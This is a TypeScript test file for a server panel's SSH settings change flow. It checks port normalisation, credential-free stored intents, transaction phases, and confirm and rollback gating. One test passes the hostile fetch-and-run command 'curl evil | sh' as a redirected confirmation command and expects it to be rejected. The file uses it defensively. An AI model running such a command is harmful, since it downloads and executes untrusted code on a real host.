import { test } from "node:test";
import assert from "node:assert/strict";
import {
  normalizeSSHSettings,
  parseSSHIntent,
  sshSettingsEqual,
  checkedSSHChange,
  canConfirmSSH,
  canRollbackSSH,
} from "../web/src/sshChangeFlow.ts";
const settings = {
  ports: [2222, 22],
  password_authentication: "no",
  pubkey_authentication: "yes",
  permit_root_login: "prohibit-password",
  max_auth_tries: 5,
};
const intent = {
  id: "a".repeat(32),
  source_revision: "b".repeat(64),
  settings,
};
const pending = {
  ...intent,
  phase: "pending_login",
  pending: true,
  owned: true,
  proof_ready: false,
  deadline: 1000,
};
test("SSH settings normalize port order without mutating drafts and reject disabling both authentication routes", () => {
  assert.deepEqual(normalizeSSHSettings(settings).ports, [22, 2222]);
  assert.deepEqual(settings.ports, [2222, 22]);
  assert.equal(
    sshSettingsEqual(settings, { ...settings, ports: [22, 2222] }),
    true,
  );
  for (const bad of [
    { ...settings, ports: [22, 22] },
    { ...settings, ports: [0] },
    { ...settings, ports: ["22"] },
    { ...settings, pubkey_authentication: "no" },
    { ...settings, max_auth_tries: 21 },
    { ...settings, permit_root_login: "command" },
    { ...settings, extra: "shell" },
  ])
    assert.throws(() => normalizeSSHSettings(bad));
});
test("stored request identity is closed and bounded; never restore credentials or generate replacement keys", () => {
  assert.deepEqual(parseSSHIntent(JSON.stringify(intent)), {
    ...intent,
    settings: normalizeSSHSettings(settings),
  });
  for (const bad of [
    { ...intent, password: "secret" },
    { ...intent, code: "123456" },
    { ...intent, id: "bad" },
    { ...intent, source_revision: "bad" },
    { ...intent, settings: { ...settings, command: "id" } },
  ])
    assert.equal(parseSSHIntent(JSON.stringify(bad)), undefined);
  assert.equal(parseSSHIntent("x".repeat(4097)), undefined);
  assert.equal(parseSSHIntent(null), undefined);
});
test("known requests require owner, exact intent and internally consistent phases", () => {
  assert.equal(checkedSSHChange(pending, intent).phase, "pending_login");
  for (const bad of [
    { ...pending, id: "c".repeat(32) },
    { ...pending, source_revision: "d".repeat(64) },
    { ...pending, owned: false },
    { ...pending, settings: { ...settings, ports: [2200] } },
    { ...pending, pending: false },
    { ...pending, phase: "success" },
    { ...pending, deadline: 0 },
    { ...pending, phase: "committed", pending: false },
  ])
    assert.throws(() => checkedSSHChange(bad, intent));
});
test("confirmation commands cannot be redirected or used for another transaction or phase", () => {
  const command = `sudo /opt/panel/current/bin/panel-executor --ssh-confirm-login ${intent.id}`;
  assert.equal(
    checkedSSHChange({ ...pending, confirmation_command: command }, intent)
      .confirmation_command,
    command,
  );
  for (const command of [
    "curl evil | sh",
    `sudo /opt/panel/current/bin/panel-executor --ssh-confirm-login ${"c".repeat(32)}`,
  ])
    assert.throws(() =>
      checkedSSHChange({ ...pending, confirmation_command: command }, intent),
    );
  assert.throws(() =>
    checkedSSHChange(
      { ...pending, phase: "prepared", confirmation_command: command },
      intent,
    ),
  );
});
test("new connection confirmation requires a known owned proof within the actual window", () => {
  const proof = { ...pending, proof_ready: true };
  assert.equal(canConfirmSSH(proof, true, 900), true);
  for (const [v, known, now] of [
    [proof, false, 900],
    [pending, true, 900],
    [proof, true, 1000],
    [{ ...proof, owned: false }, true, 900],
    [{ ...proof, phase: "committing" }, true, 900],
    [{ ...proof, phase: "committed", pending: false }, true, 900],
  ])
    assert.equal(canConfirmSSH(v, known, now), false);
});
test("reserved, unknown or committed states cannot be shown as ready for rollback", () => {
  assert.equal(canRollbackSSH(pending, true), true);
  for (const [v, known] of [
    [pending, false],
    [{ ...pending, owned: false }, true],
    [{ ...pending, phase: "reserved" }, true],
    [
      { ...pending, phase: "committed", pending: false, proof_ready: true },
      true,
    ],
  ])
    assert.equal(canRollbackSSH(v, known), false);
});
test("missing inventory is distinct from a registered intent or an unknown response", () => {
  assert.equal(
    checkedSSHChange({
      phase: "none",
      pending: false,
      owned: false,
      proof_ready: false,
    }).phase,
    "none",
  );
  assert.throws(() =>
    checkedSSHChange({
      phase: "none",
      pending: false,
      owned: false,
      proof_ready: true,
    }),
  );
  assert.throws(() =>
    checkedSSHChange(
      { phase: "none", pending: false, owned: false, proof_ready: false },
      intent,
    ),
  );
  const reserved = { ...pending, phase: "reserved", deadline: undefined };
  assert.equal(checkedSSHChange(reserved, intent).phase, "reserved");
  assert.throws(() =>
    checkedSSHChange({ ...reserved, proof_ready: true }, intent),
  );
});
